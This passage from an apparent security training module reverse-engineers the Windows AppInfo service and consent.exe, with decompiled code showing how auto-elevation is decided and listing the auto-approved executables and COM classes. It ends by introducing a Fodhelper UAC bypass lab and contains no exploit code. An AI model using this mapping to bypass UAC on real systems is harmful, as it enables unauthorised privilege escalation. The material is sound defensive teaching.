Then, at line 893, the function uses [RtlDosPathNameToRelativeNtPathName_U_WithStatus](https://learn.microsoft.com/en-us/windows/win32/devnotes/rtldospathnametontpathname_u_withstatus) to convert the path to its NT format.

```c
// <SNIP>

  v49 = RtlDosPathNameToRelativeNtPathName_U_WithStatus(DocExecutablePath, &NtExecutablePath, 0i64, &RelativeName);
  if ( v49 < 0 )
  {
    v123 = RtlNtStatusToDosErrorNoTeb(v49);
    goto LABEL_292;

// <SNIP>
```

Next, at line 910, `RAiLaunchAdminProcess` performs a series of path validation checks to compute the `ExecutablePathFlag` based on directory location, known trust lists, `OriginalFileName` validation, and special cases such as `%SystemRoot%\System32\Sysprep\sysprep.exe` and `InetMgr.exe`:

```c
// <SNIP>

  for ( i = 0; i < 3; ++i )
  {
    if ( RtlPrefixUnicodeString(&g_Dirs + i, &String2, 1u) )
      break;
  }
  if ( i != 1 )
  {
    if ( i != 3 && (!i || i == 2 && g_bPFX86Supported) )
      AipCheckSecurePFDirectory(&String2, &v134);
    goto LABEL_85;
  }
  for ( j = 0; j < 0x20; ++j )
  {
    if ( RtlPrefixUnicodeString((PCUNICODE_STRING)&g_ExcludedWinDir + j, &String2, 1u) )
      break;
  }
  if ( j != 32 )
    goto LABEL_85;
  v134 = 0x2000;
  for ( k = 0; k < 5; ++k )
  {
    if ( RtlPrefixUnicodeString((PCUNICODE_STRING)&g_IncludedWinDir + k, &String2, 1u) )
      break;
  }
  if ( k == 5 && wcschr(&String2.Buffer[(unsigned __int64)(unsigned __int16)word_180033028 >> 1], 0x5Cu) )
    goto LABEL_85;
  v134 = 24576;
  v53 = 0;
  while ( !RtlEqualUnicodeString((PCUNICODE_STRING)&g_IncludedXmtExe + v53, &String2, 1u) )
  {

// <SNIP>
```

The check follows the following logic:

* If the executable is not located under Program Files, Program Files (x86), or Windows directories, `ExecutablePathFlag` is set to `0`. If it is located in one of these directories, further checks are applied.
* If the executable is located in Program Files or Program Files (x86) and resides in one of the following subfolders: `Windows Defender`, `Windows Journal`, `Windows Media Player`, or `Windows Multipoint Server`, `ExecutablePathFlag` is set to `0x4000`. Otherwise, it is set to `0x2000`.
* If the executable is located in a Windows directory listed in the `g_lpExcludedWindowsDirs` array (for example, `Debug`, `Temp`, or `System32\Tasks`), `ExecutablePathFlag` is set to `0`. If not, further checks are applied and `ExecutablePathFlag` is set to `0x2000`.
* If the executable is located in `System32`, `SysWow64`, `ehome`, `ImmersiveControlPanel`, or `Adam`, further checks are performed and `ExecutablePathFlag` is set to `0x6000`. Otherwise, `RAiLaunchAdminProcess` continues without additional checks and keeps the current `ExecutablePathFlag` value.
* If the executable is either `System32\Sysprep\sysprep.exe` or `System32\inetsrv\InetMgr.exe`, and its file name matches the `OriginalFilename` retrieved through `GetFileVersionInfoExW`, `ExecutablePathFlag` is set to `0x800000`. If the names do not match, `ExecutablePathFlag` is set to `0x400000` instead.
* If the executable is located at the root of the `System32` or `SysWow64` directories, `ExecutablePathFlag` is set to `0x200000`.

Once the flag is computed, it calls `AiIsEXESafeToAutoApprove` at line 979 to determine whether the executable qualifies for auto-elevation. Auto-elevation allows trusted binaries to run with an administrator token `without UAC prompting`:

```c
// <SNIP>
  
  if ( ExecutablePath_1 )
    v55 = ExecutablePath_1;
  else
    v55 = (const unsigned __int16 *)v142;
  AiIsEXESafeToAutoApprove(v55, hFileExecutablePath, (const unsigned __int16 *)v142, &v134, (unsigned __int16 **)&hMem);
  v56 = RpcRevertToSelf();
  if ( v56 )
  {
    Reply = v56;
    goto LABEL_287;
  }

// <SNIP>
```

At line 79, `AiIsEXESafeToAutoApprove` first checks the `EnableRestrictedAutoApprove` registry value. If it is disabled and the flag `0x4000` is set, additional checks proceed:

```c
__int64 __fastcall AiIsEXESafeToAutoApprove(
        const unsigned __int16 *a1,
        HANDLE hFile,
        unsigned __int16 *a3,
        unsigned int *a4,
        HLOCAL *a5)
{

// <SNIP>

  EnableRestrictedAutoApprove = 1;
  if ( !RegGetValueW(
          HKEY_LOCAL_MACHINE,
          L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System",
          L"EnableRestrictedAutoApprove",
          0x10u,
          0i64,
          pvData,
          pcbData) )
    EnableRestrictedAutoApprove = pvData[0] != 0;
  pExecutablePathFlag = *vExecutablePathFlag;
  if ( !EnableRestrictedAutoApprove )
  {
    if ( (pExecutablePathFlag & 0x4000) != 0 )
    {
LABEL_7:
      vExecutablePath = wcsrchr(lpExecutablePath, '\\');
      if ( vExecutablePath )
        ExecutablePath_1 = vExecutablePath + 1;
      else
        ExecutablePath_1 = lpExecutablePath;

// <SNIP>
```

If `EnableRestrictedAutoApprove` is enabled, `ExecutablePathFlag` must include `0x200000` before continuing. This check can be seen at line 299 of the `AiIsEXESafeToAutoApprove` decompilation output:

```c
// <SNIP>

LABEL_33:
    WPP_SF_(v26[2], v27, &WPP_c734c9c6898434c25b400a3af4f1e5e5_Traceguids);
    goto LABEL_22;
  }
  if ( (pExecutablePathFlag & 0x200000) != 0 )
    goto LABEL_7;

// <SNIP>
```

Next, at line 126, `AiIsEXESafeToAutoApprove` uses the [QueryActCtxSettingsW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-queryactctxsettingsw) function to retrieve the `autoElevate` value from the application manifest. The function considers the executable eligible for auto-elevation if `autoElevate` is set to `true`. 

```c
// <SNIP>

      FileMappingW = CreateFileMappingW(hFile, 0i64, 0x11000002u, 0, 0, 0i64);
      v19 = FileMappingW;
      if ( FileMappingW )
      {
        v20 = (HMODULE)MapViewOfFile(FileMappingW, 4u, 0, 0, 0i64);
        v21 = v20;
        if ( v20 )
        {
          pActCtx.dwFlags |= 0x80u;
          pActCtx.hModule = v20;
          v50[0] = 24i64;
          v50[1] = 1i64;
          v50[2] = 0i64;
          *(_QWORD *)pvData = 0i64;
          if ( (int)LdrResSearchResource(v20, v50, 3i64, 48i64, pcbData, pvData, 0i64, 0i64) >= 0 )
          {
            v22 = CreateActCtxW(&pActCtx);
            if ( v22 != (HANDLE)-1i64 )
            {
              if ( QueryActCtxSettingsW(0, v22, 0i64, L"autoElevate", (PWSTR)pvBuffer, 8ui64, 0i64) )
                v17 = ((pvBuffer[0] - 84) & 0xFFDF) == 0;
              ReleaseActCtx(v22);
            }
          }
          UnmapViewOfFile(v21);
        }
        CloseHandle(v19);
        if ( v17 )
          goto LABEL_39;
        vExecutablePathFlag = a4;
      }

// <SNIP>
```

Otherwise, it checks whether the executable name is listed in `g_lpAutoApproveEXEList` and validates its signature and `OriginalFileName` through `AipIsValidAutoApprovalEXE` to ensure that these executables were not altered (line 155):

```c
// <SNIP>

      if ( !bsearch(ExecutablePath_1, &g_lpAutoApproveEXEList, 0xAui64, 8ui64, AipCompareEXE) )
      {
LABEL_20:
        v5 = a5;
LABEL_21:
        v10 = L"NULL";
        goto LABEL_22;
      }
      if ( !AipIsValidAutoApprovalEXE(v46, lpExecutablePath) )
      {
        *vExecutablePathFlag |= 0x400000u;
        goto LABEL_20;
      }

// <SNIP>
```

By inspecting the contents of `g_lpAutoApproveEXEList`, we can view the list of these processes:

```text
<SNIP>
.data:0000000180032010 ; unsigned short const * near * g_lpAutoApproveEXEList
.data:0000000180032010 ?g_lpAutoApproveEXEList@@3PAPEBGA dq offset aCttunesvrExe
.data:0000000180032010                                         ; DATA XREF: AiIsEXESafeToAutoApprove(ushort const *,void *,ushort const *,ulong *,ushort * *)+29A↑o
.data:0000000180032010                                         ; "cttunesvr.exe"
.data:0000000180032018                 dq offset aInetmgrExe   ; "inetmgr.exe"
.data:0000000180032020                 dq offset aMigsetupExe  ; "migsetup.exe"
.data:0000000180032028                 dq offset aMmcExe       ; "mmc.exe"
.data:0000000180032030                 dq offset aOobeExe      ; "oobe.exe"
.data:0000000180032038                 dq offset aPkgmgrExe    ; "pkgmgr.exe"
.data:0000000180032040                 dq offset aProvisionshare ; "provisionshare.exe"
.data:0000000180032048                 dq offset aProvisionstora ; "provisionstorage.exe"
.data:0000000180032050                 dq offset aSpinstallExe ; "spinstall.exe"
.data:0000000180032058                 dq offset aWinsatExe    ; "winsat.exe"
<SNIP>
```

`AipIsValidAutoApprovalEXE` relies on `WTGetSignatureInfo` for signature verification and `AipMatchesOriginalFileName` for file name integrity. As shown above, the function's success results in flag `0x1010000` in `ExecutablePathFlag`; failure sets `0x400000`.

```c
bool __fastcall AipIsValidAutoApprovalEXE(void *a1, const unsigned __int16 *a2)
{
  char v4; // di
  struct _UNICODE_STRING DestinationString; // [rsp+30h] [rbp-78h] BYREF
  int v7; // [rsp+40h] [rbp-68h] BYREF
  int v8[23]; // [rsp+44h] [rbp-64h] BYREF

  v4 = 0;
  memset_0(v8, 0, 0x54ui64);
  v7 = 88;
  if ( (int)WTGetSignatureInfo(a2, a1, 6146i64, &v7, 0i64, 0i64) >= 0 && (unsigned int)(v8[0] - 5) <= 1 && v8[20] )
  {
    RtlInitUnicodeString(&DestinationString, a2);
    return AipMatchesOriginalFileName(&DestinationString) != 0;
  }
  return v4;
}
```

If the target is `mmc.exe`, the function iterates through the list at `off_180026F50`, which contains `mmc.exe` followed by its associated `.msc` snap-in applets. It compares the executable name against the list entries, and if `mmc.exe` matches the second entry in the iteration (indicating a trusted applet), `0x1010000` is set in `ExecutablePathFlag`; otherwise, the function exits.

```c
 MmcExe = (const wchar_t **)off_180026F50;
      v29 = 0;
      do
      {
        if ( !_wcsicmp(vExecutablePath_1, *MmcExe) )
          break;
        ++v29;
        MmcExe += 3;
      }
      while ( !v29 );
      if ( v29 == 1 )
      {
        vExecutablePathFlag = a4;
        *a4 |= 0x1010000u;
        goto LABEL_20;
      }
```


# AppInfo Service Internals - Part 2
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the previous section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>


<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **appinfo.dll.i64**: `C:\Users\Administrator\Desktop\Executables Reverse\appinfo.dll.i64`
- **consent.exe.i64 (Copy)**: `C:\Users\Administrator\Desktop\Executables Reverse\consent.exe.i64`
---

`off_180026F50` points first to `mmc.exe` and then the next entry points to `off_180026CC0`, which is the array of [Microsoft Management Console (MMC) snap-in applets](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/mmc/mmc-snap-ins). Thus, after the first entry `mmc.exe`, `v28 + 1` in the code block below will be `off_180026CC0`, which is the start of the list on which the function will iterate to identify MMC applets.

```text
.rdata:0000000180026F50 off_180026F50   dq offset aMmcExe       ; DATA XREF: AiIsEXESafeToAutoApprove(ushort const *,void *,ushort const *,ulong *,ushort * *)+54DD↑o
.rdata:0000000180026F50                                         ; AiIsEXESafeToAutoApprove(ushort const *,void *,ushort const *,ulong *,ushort * *)+55A9↑o
.rdata:0000000180026F50                                         ; "mmc.exe"
.rdata:0000000180026F58                 dq offset off_180026CC0 ; "adfs.msc"

<SNIP>
```

```text
.rdata:0000000180026CC0 off_180026CC0   dq offset aAdfsMsc      ; DATA XREF: .rdata:0000000180026F58↓o
.rdata:0000000180026CC0                                         ; "adfs.msc"
.rdata:0000000180026CC8                 dq offset aAdmgmtMsc    ; "admgmt.msc"
.rdata:0000000180026CD0                 dq offset aAdrmsadminMsc ; "adrmsadmin.msc"
.rdata:0000000180026CD8                 dq offset aAdsieditMsc  ; "adsiedit.msc"
.rdata:0000000180026CE0                 dq offset aAppsrvMsc    ; "appsrv.msc"
.rdata:0000000180026CE8                 dq offset aAppsrv64Msc  ; "appsrv64.msc"
.rdata:0000000180026CF0                 dq offset aAzmanMsc     ; "azman.msc"
.rdata:0000000180026CF8                 dq offset aCertmgrMsc   ; "certmgr.msc"
.rdata:0000000180026D00                 dq offset aCertsrvMsc   ; "certsrv.msc"
.rdata:0000000180026D08                 dq offset aCerttmplMsc  ; "certtmpl.msc"
.rdata:0000000180026D10                 dq offset aCiadminMsc   ; "ciadmin.msc"
.rdata:0000000180026D18                 dq offset aCiadvMsc     ; "ciadv.msc"
.rdata:0000000180026D20                 dq offset aCluadminMsc  ; "cluadmin.msc"
.rdata:0000000180026D28                 dq offset aComexpMsc    ; "comexp.msc"
.rdata:0000000180026D30                 dq offset aCompmgmtMsc  ; "compmgmt.msc"
.rdata:0000000180026D38                 dq offset aDa6to4Msc    ; "da6to4.msc"
.rdata:0000000180026D40                 dq offset aDaiphttpsMsc ; "daiphttps.msc"
.rdata:0000000180026D48                 dq offset aDaipsecdosMsc ; "daipsecdos.msc"
.rdata:0000000180026D50                 dq offset aDaisatapMsc  ; "daisatap.msc"
.rdata:0000000180026D58                 dq offset aDamgmtMsc    ; "damgmt.msc"
.rdata:0000000180026D60                 dq offset aDatrdrMsc    ; "datrdr.msc"
.rdata:0000000180026D68                 dq offset aDatrdsMsc    ; "datrds.msc"
.rdata:0000000180026D70                 dq offset aDevmgmtMsc   ; "devmgmt.msc"
.rdata:0000000180026D78                 dq offset aDfsguiMsc    ; "dfsgui.msc"
.rdata:0000000180026D80                 dq offset aDfsmgmtMsc   ; "dfsmgmt.msc"

<SNIP>
```

Thus, `ExecutablePathFlag` will be set to `0x1010000` in the following two cases:

1. When the executable is listed in the auto-approve list and passes all validation checks for trusted directories.
2. When the target is `mmc.exe` and it launches a trusted `.msc` snap-in from the list at `off_180026CC0`.

Now that we have examined the internals of `AiIsEXESafeToAutoApprove`, let's return to `RAiLaunchAdminProcess`, which at line 1080 calls `AiCheckLUA`, preparing to trigger the UAC dialog:


```c
Reply = AiCheckLUA(
              RequestUACLevel,
              &ExecutablePathFlag,
              Reason,
              ParentProcessTokenHandle,
              TokenType,
              v73,
              v180,
              v72,
              TimeOut,
              &Handle);
    if ( Reply )
    {
      ExecutablePath_1 = Source;
      goto LABEL_335;
    }
    if ( !Handle )
    {
      ExecutablePath_1 = Source;
      goto LABEL_337;
    }
```


`AiCheckLUA` verifies the parent token and reads `EnableAutomaticAdmin` and `ValidateAdminCodeSignatures` registry keys. It then calls `AiLaunchConsentUI` at line 259:

```c
__int64 __fastcall AiCheckLUA(
        int a1,
        int *a2,
        int a3,
        void *a4,
        __int64 a5,
        __int64 a6,
        __int64 a7,
        int a8,
        int a9,
        _QWORD *a10)
{
// <SNIP>

    v29 = AiLaunchConsentUI(
            ParentProcessTokenHandle,
            var_ExeParams,
            var_hWindowsStation,
            Hwnd,
            ParentProcessTokenInformation,
            pExecutablePathFlag,
            Reason,
            Timeout,
            &ExistingTokenHandle);

// <SNIP>
```

`AiLaunchConsentUI` determines UAC behavior based on `ExecutablePathFlag`, `ConsentPromptBehaviorAdmin`, `ConsentPromptBehaviorUser`, and secure desktop configuration:

```c
__int64 __fastcall AiLaunchConsentUI(
        __int64 a1,
        __int64 a2,
        unsigned __int16 *a3,
        __int64 a4,
        unsigned int a5,
        int a6,
        int a7,
        DWORD dwMilliseconds,
        _QWORD *a9)
{
// <SNIP>

  if ( !RegOpenKeyExW(
          HKEY_LOCAL_MACHINE,
          L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System",
          0,
          0x20019u,
          &hKey) )
  {
    cbData[0] = 4;
    v16 = (a6 & 0x20) != 0 ? L"ConsentPromptBehaviorAdmin" : L"ConsentPromptBehaviorUser";
    if ( !RegQueryValueExW(hKey, v16, 0i64, Type, Data, cbData)
      && Type[0] == 4
      && cbData[0] == 4
      && *(_DWORD *)Data < 6u )
    {
      v15 = *(_DWORD *)Data;
    }

// <SNIP>
```

It then locks the session with `AipGetSessionLock`, builds the `consent.exe` command line, and prepares process parameters at line 272:

```c
 ConsentUIParams->PathFlagConverted = ExecutablePathFlagConverted;
  CurrentProcessId = GetCurrentProcessId();
  LODWORD(ConsentUIParamsSize) = ConsentUIParams->size;
  swprintf_s(Buffer, 0x3Dui64, L"consent.exe %u %u %p", CurrentProcessId, ConsentUIParamsSize, ConsentUIParams);
  *(_DWORD *)Data = ParentProcessTokenInformation;
  *(_QWORD *)Type = 0i64;
  *(_QWORD *)cbData = 0i64;
```


`ConsentUIParams` is a structure of type `CONSENTUI_PARAM_HEADER`:

```c
struct CONSENTUI_PARAM_HEADER {
    unsigned int size;
    unsigned int ParamType;
    unsigned int ConsentPromptBehavior;
    unsigned int unk2;
    QWORD hwnd;
    QWORD ParentProcessTokenHandle;
    unsigned int ElvReason;
    unsigned int Session;
    QWORD SessionLock;
    unsigned int PathFlagConverted;
    unsigned int ulPerfTrackId;
    QWORD TokenHandle;
    QWORD ExecutableFileHandle;
    QWORD ApplicationNameOffset;
    QWORD ExecFileOffset;
    QWORD CommandLineOffset;
    QWORD CommandLineEndOffset;
};
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><code>CONSENTUI_PARAM_HEADER</code> is an undocumented structure, so its layout is not publicly known, although alternative definitions can be found in <a href="https://github.com/wwh1004/AmsiBypassUacDetector/blob/1ce44104d58fdc7d7e1bffe7bd0e81d60c2b75fc/AmsiBypassUacDetector/appinfo.h#L27">other open sources such as GitHub</a>.</p>
    </div>
</div>


At line 323, `Consent.exe` is spawned in a suspended state using `AiLaunchProcess`, with the access token and `Windows Station` information passed as parameters. The `hWindowsStation` handle controls where the graphical interface of the newly launched process will be displayed:

```c
// <SNIP>


  if ( !SessionLock )
  {
    ExitCode = AiLaunchProcess(
                 0i64,
                 ProcessToken,
                 0i64,
                 0x1000080u,
                 0i64,
                 consent_buffer,
                 0x400u,
                 0i64,
                 hWindowsStation,
                 0i64,
                 ParentProcessTokenInformation,
                 0i64,
                 0,
                 0i64,
                 0i64,
                 0i64,
                 &hThread);
    SessionLock = ExitCode;
    if ( !ExitCode )
    {
      ExitCode = AipVerifyConsent(hThread.hProcess);
      SessionLock = ExitCode;

// <SNIP>
```

`AipVerifyConsent` checks for hijacking, then at line 348, `ResumeThread` wakes `consent.exe`. The function waits for completion and reads the exit code using `GetExitCodeProcess`:

```c
// <SNIP>

   SessionLock = ExitCode;
    if ( !ExitCode )
    {
      ExitCode = AipVerifyConsent(hThread.hProcess);
      SessionLock = ExitCode;
      if ( !ExitCode )
      {
        ResumeThread(hThread.hThread);
        ExitCode = WaitForSingleObject(hThread.hProcess, dwMilliseconds);
        SessionLock = ExitCode;
        if ( !ExitCode )
        {
          if ( !GetExitCodeProcess(hThread.hProcess, &ExitCode) )
          {
            SessionLock = GetLastError();
            ExitCode = SessionLock;
            goto LABEL_74;
          }
          SessionLock = ExitCode;
          if ( ExitCode )
          {
            v28 = Handle;
            if ( !Handle )
              goto LABEL_74;
          }
          else
          {
            v22 = Handle;
            if ( (v14 & 0x10000) == 0 || !Handle )
              goto LABEL_73;
            v30 = AipMarkAutoApprovedToken(Handle);

// <SNIP>
```

At line 248 of its `WinMain` function, the `consent.exe` process parses arguments to extract the AppInfo PID and the `ConsentUIParam` structure:

```c
int __stdcall WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nShowCmd)
{
// <SNIP>

  CommandLineW = GetCommandLineW();
  v38 = CommandLineToArgvW(CommandLineW, (int *)&SecurityMode);
  v39 = (const wchar_t **)v38;
  if ( v38 )
  {
    if ( (int)SecurityMode < 4
      || (swscanf_s(v38[1], L"%u", &v102), !v102)
      || (v102 & 3) != 0
      || (swscanf_s(v39[2], L"%u", NumberOfBytesToRead), !NumberOfBytesToRead[0])
      || (swscanf_s(v39[3], L"%p", &BaseAddress), !BaseAddress) )
    {
      v36 = 0xC000000D;
    }
  }
  else
  {
    v36 = 0xC0000017;
  }

// <SNIP>
```

Then, at line 281, it uses `NtOpenProcess` to open and obtain a handle to the AppInfo service process, and `CuipGetParameters` to read and extract the `ConsentUIParam` structure from the AppInfo service process.

```c
// <SNIP>

v44 = NtOpenProcess(&ProcessHandle, 0x70u, &ObjectAttributes, &ClientId);
  if ( v44 < 0 )
  {
    v40 = RtlNtStatusToDosError(v44);
    LastError = v40;
    v41 = WPP_GLOBAL_Control;
    if ( (_UNKNOWN *)WPP_GLOBAL_Control == &WPP_GLOBAL_Control || (*(_BYTE *)(WPP_GLOBAL_Control + 28i64) & 2) == 0 )
      goto LABEL_149;
    v42 = 12i64;
    goto LABEL_95;
  }
  Parameters = CuipGetParameters(
                 ProcessHandle,
                 NumberOfBytesToRead[0],
                 BaseAddress,
                 (struct _CONSENTUI_PARAM_HEADER **)&SecurityDescriptor);
  if ( Parameters < 0 )
  {
    v46 = RtlNtStatusToDosError(Parameters);
    LastError = v46;
    if ( (_UNKNOWN *)WPP_GLOBAL_Control != &WPP_GLOBAL_Control && (*(_BYTE *)(WPP_GLOBAL_Control + 28i64) & 2) != 0 )
      WPP_SF_D(*(_QWORD *)(WPP_GLOBAL_Control + 16i64), 13i64, &WPP_987370a0d72f3d3c9930855f1b4fd33c_Traceguids, v46);
    v6 = (unsigned int *)SecurityDescriptor;
    goto LABEL_149;
  }

// <SNIP>
```

Once the `ConsentUIParam` structure is obtained, `consent.exe` calls `CuiGetContextInformation` at line 448 to retrieve the `CREDUI_CONTEXT` structure, which provides trust and application type information (EXE, COM, MSI, AxIS) based on the computed `ExecutablePathFlag` and the binary signature. This function allows determining the application type; as seen when inspecting `AiEnableDesktopRpcInterface`, there are additional callback functions for different application types. 

```c
// <SNIP>

  ContextInformation = CuiGetContextInformation(
                         ConsentUIParamsSize,
                         (struct _CONSENTUI_PARAM_HEADER *)ConsentUIParams,
                         &flag,
                         (struct _CREDUI_CONTEXT *)hCREDUI_CONTEXT);

// <SNIP>
```

After that `CuiCheckElevationAutoApprovalMedium` determines if auto-approval applies to the target and sets `AutoApproveType` at line 813 of the `WinMain` function.

```c
// <SNIP>

      v64 = CuiCheckElevationAutoApprovalMedium(
              (struct _CONSENTUI_PARAM_HEADER *)ConsentUIParams,
              (struct _CREDUI_CONTEXT *)hCREDUI_CONTEXT,
              (enum _AUTO_APPROVE_TYPE *)&AutoApproveType);
	  v35 = AutoApproveType;

// <SNIP>
```

To check if a COM class should be auto-approved, `CuiCheckElevationAutoApprovalMedium` internally calls `CuiIsCOMClassAutoApprovable` at line 30 and verifies whether `PathFlagConverted` has the `0x100` flag set. For regular executables, `CuiCheckElevationAutoApprovalMedium` simply checks if the `0x100` flag is set in `PathFlagConverted` as well.

```c
__int64 __fastcall CuiCheckElevationAutoApprovalMedium(
        struct _CONSENTUI_PARAM_HEADER *a1,
        struct _CREDUI_CONTEXT *a2,
        enum _AUTO_APPROVE_TYPE *a3)
{
// <SNIP>

  if ( ImpersonateLoggedOnUser(ParentProcessTokenHandle) )
  {
    ParamType = ConsentUIParams->ParamType;
    if ( ParamType )
    {
      if ( ParamType == 1 )
      {
        if ( !(unsigned int)CuiIsCOMClassAutoApprovable((struct _GUID *)&ConsentUIParams->CommandLineEndOffset)
          || (int)CuiUpdateContextInformation(
                    (LPCWSTR)ConsentUIParams->CommandLineOffset,
                    BYTE1(ConsentUIParams->PathFlagConverted) & 1,
                    a2) < 0
          || *(_DWORD *)a2 != 3
          || (ConsentUIParams->PathFlagConverted & 0x100) == 0 )
        {
          goto LABEL_23;
        }
        goto LABEL_22;
      }
      v10 = ParamType == 2;
    }
    else
    {
      if ( (ConsentUIParams->PathFlagConverted & 0x100) == 0 )
      {
        *(_DWORD *)a3 = 0;
LABEL_23:
        RevertToSelf();
        goto LABEL_24;
      }
      CommandLineEndOffset = (const WCHAR *)ConsentUIParams->CommandLineEndOffset;

// <SNIP>
```

`CuiIsCOMClassAutoApprovable` verifies if a COM class is eligible for auto-approval by checking the `COMAutoApprovalList` stored in the registry key `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\UAC`.

```c
__int64 __fastcall CuiIsCOMClassAutoApprovable(struct _GUID *a1)
{
  unsigned int v1; // ebx
  int pvData; // [rsp+40h] [rbp-78h] BYREF
  DWORD pcbData[3]; // [rsp+44h] [rbp-74h] BYREF
  OLECHAR sz[40]; // [rsp+50h] [rbp-68h] BYREF

  v1 = 0;
  pcbData[0] = 4;
  pvData = 0;
  sz[0] = 0;
  StringFromGUID2(a1, sz, 39);
  if ( !RegGetValueW(
          HKEY_LOCAL_MACHINE,
          L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\UAC\\COMAutoApprovalList",
          sz,
          0x10u,
          0i64,
          &pvData,
          pcbData) )
    LOBYTE(v1) = pvData != 0;
  if ( (_UNKNOWN *)WPP_GLOBAL_Control != &WPP_GLOBAL_Control && (*(_BYTE *)(WPP_GLOBAL_Control + 28i64) & 2) != 0 )
    WPP_SF_Sd(
      *(_QWORD *)(WPP_GLOBAL_Control + 16i64),
      10,
      (unsigned int)&WPP_3d93b7323a903a71f6d346154c1b1bb3_Traceguids,
      (unsigned int)sz,
      v1);
  return v1;
}
```

We can display the list of GUIDs for these different COM components and inspect them individually using `reg query` as follows:

```shell
C:\Users\Administrator>reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\UAC\COMAutoApprovalList"

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\UAC\COMAutoApprovalList
    {00393519-3A67-4507-A2B8-85146167ACA7}    REG_DWORD    0x1
    {01776DF3-B9AF-4E50-9B1C-56E93116D704}    REG_DWORD    0x1
    {01D0A625-782D-4777-8D4E-547E6457FAD5}    REG_DWORD    0x1
    {03e15b2e-cca6-451c-8fb0-1e2ee37a27dd}    REG_DWORD    0x1
    {05e780b1-35bb-4450-ab46-34f25b63ea79}    REG_DWORD    0x1
    {08d450b7-f7e5-4424-8229-11888adb7c14}    REG_DWORD    0x1
    {0968e258-16c7-4dba-aa86-462dd61e31a3}    REG_DWORD    0x1
    {0C3B05FB-3498-40C3-9C03-4B22D735550C}    REG_DWORD    0x1
    {0c98b8bc-273c-464d-938a-b9709607e137}    REG_DWORD    0x1
    {0CA545C6-37AD-4A6C-BF92-9F7610067EF5}    REG_DWORD    0x1
    {0da7bfdf-c0a0-44eb-be82-b7a82c4721de}    REG_DWORD    0x1
	<SNIP>

C:\Users\Administrator>reg query "HKCR\CLSID\{884e2050-217d-11da-b2a4-000e7bbb2b09}"

HKEY_CLASSES_ROOT\CLSID\{884e2050-217d-11da-b2a4-000e7bbb2b09}
    (Default)    REG_SZ    X509 Enrollment Helper
    LocalizedString    REG_EXPAND_SZ    @%systemroot%\system32\CertEnroll.dll,-490

HKEY_CLASSES_ROOT\CLSID\{884e2050-217d-11da-b2a4-000e7bbb2b09}\Elevation
HKEY_CLASSES_ROOT\CLSID\{884e2050-217d-11da-b2a4-000e7bbb2b09}\LocalServer32
HKEY_CLASSES_ROOT\CLSID\{884e2050-217d-11da-b2a4-000e7bbb2b09}\ProgID
HKEY_CLASSES_ROOT\CLSID\{884e2050-217d-11da-b2a4-000e7bbb2b09}\VersionIndependentProgID
```

`consent.exe` then performs an [AMSI](https://learn.microsoft.com/en-us/windows/win32/amsi/antimalware-scan-interface-portal) scan using `CuiPerformAMScan` and calls `CuiGetTokenForApp`, which displays the UAC dialog and handles user consent.

```c
// <SNIP>

          while ( 1 )
          {
            TokenForApp = CuiGetTokenForApp(
                            v76,
                            ConsentUIParams,
                            hCREDUI_CONTEXT,
                            LastError,
                            v35,
                            v74,
                            v4,
                            &Handle,
                            &hHandle);
            LastError = TokenForApp;
            if ( ConsentUIParams[2] == 3 && ConsentUIParams[1] == 4 )
            {
              v10 = (struct HAMSCANCONTEXT__ *)hMem;
              goto LABEL_149;
            }
            if ( TokenForApp || !Handle )
            {

// <SNIP>
```

If approved, `consent.exe` exits with code `0x0`; otherwise, it returns `0x4c7`. When approval succeeds, `RAiLaunchAdminProcess` (`appinfo.dll`) calls `AiLaunchProcess` to spawn the target executable via `CreateProcessAsUserW`.

```c
void __fastcall RAiLaunchAdminProcess(
        struct _RPC_ASYNC_STATE *a1,
        void *a2,
        unsigned __int16 *a3,
        unsigned __int16 *a4,
        int a5,
        unsigned int a6,
        unsigned __int16 *a7,
        unsigned __int16 *a8,
        struct _APPINFO_STARTUPINFO *a9,
        __int64 a10,
        int TimeOut,
        struct _PROCESS_INFORMATION *a12,
        unsigned int *a13)
{
// <SNIP>

  pTokenInformation = pTokenInformation_1;
        v77 = ParentProcessHandle;
        v78 = AiLaunchProcess(
                ParentProcessHandle,
                hParentTokenSessionId,
                hFileExecutablePath,
                ExecutablePathFlag,
                ExecutablePath_1,
                CommandLine,
                CreationFlags,
                (const unsigned __int16 *)CurrentDirectory,
                hWindowsStation,
                StartupInfo,
                pTokenInformation,
                0i64,
                StartFlag,
                0i64,
                0i64,
                0i64,
                ProcessInfo);

// <SNIP>
```

### Summary

Usually, most Windows executables and Control Panel applets do not trigger elevation prompts for administrative users. This is due to a mechanism called auto-elevation, which allows programs to run automatically using the administrator access token. The requirements for auto-elevation are:

* The executable must be located in a trusted location and be signed.
* Executable files are auto-elevated if their manifest sets `autoElevate` to `true` or if they are included in `AutoApproveEXEList`.
* COM classes are eligible for auto-approval if they are listed in `COMAutoApprovalList`.


# Fodhelper UAC Bypass Analysis - T1548.002
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, compiled samples and tools are located at:</u>

* **sigcheck.exe**: `C:\Users\Administrator\Desktop\SysinternalsSuite\sigcheck.exe`
* **fodhelper.exe (Copy)**: `C:\Users\Administrator\Desktop\Executables Reverse\fodhelper.exe`
